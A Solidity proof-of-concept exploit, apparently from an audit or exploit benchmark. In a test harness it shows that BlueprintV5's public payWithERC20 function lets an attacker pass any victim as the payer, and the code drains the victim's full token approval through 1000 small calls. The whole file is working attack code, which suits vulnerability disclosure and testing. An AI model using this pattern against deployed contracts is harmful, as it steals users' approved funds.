// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_260_L01_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);

        uint256 cost = 10e18;
        uint256 allowance = 100e18;
        uint256 dust = 1e17; // 0.1 token per call
        uint256 iterations = allowance / dust; // 1000 calls

        // Normal deployment configuration: enable payment token and set cost.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), cost);

        // Victim holds tokens and approves BlueprintV5 for intended agent creation.
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), allowance);

        uint256 victimBefore = mockToken.balanceOf(victim);
        uint256 attackerBefore = mockToken.balanceOf(attacker);

        // Attacker repeatedly calls the public payment primitive with victim as fromAddress.
        vm.startPrank(attacker);
        for (uint256 i = 0; i < iterations; i++) {
            blueprint.payWithERC20(address(mockToken), dust, victim, attacker);
        }
        vm.stopPrank();

        uint256 victimAfter = mockToken.balanceOf(victim);
        uint256 attackerAfter = mockToken.balanceOf(attacker);
        uint256 drained = victimBefore - victimAfter;
        uint256 gained = attackerAfter - attackerBefore;

        _impact("cond_victim_extra_approval", 1);
        _impact("victim_loss", drained);
        _impact("attacker_gain", gained);
        _impact("funds_at_risk", allowance);
        _impact("token_decimals", 18);

        require(drained == allowance, "victim allowance not fully drained");
        require(gained == allowance, "attacker did not gain full allowance");
        require(mockToken.allowance(victim, address(blueprint)) == 0, "allowance not exhausted");
    }
}
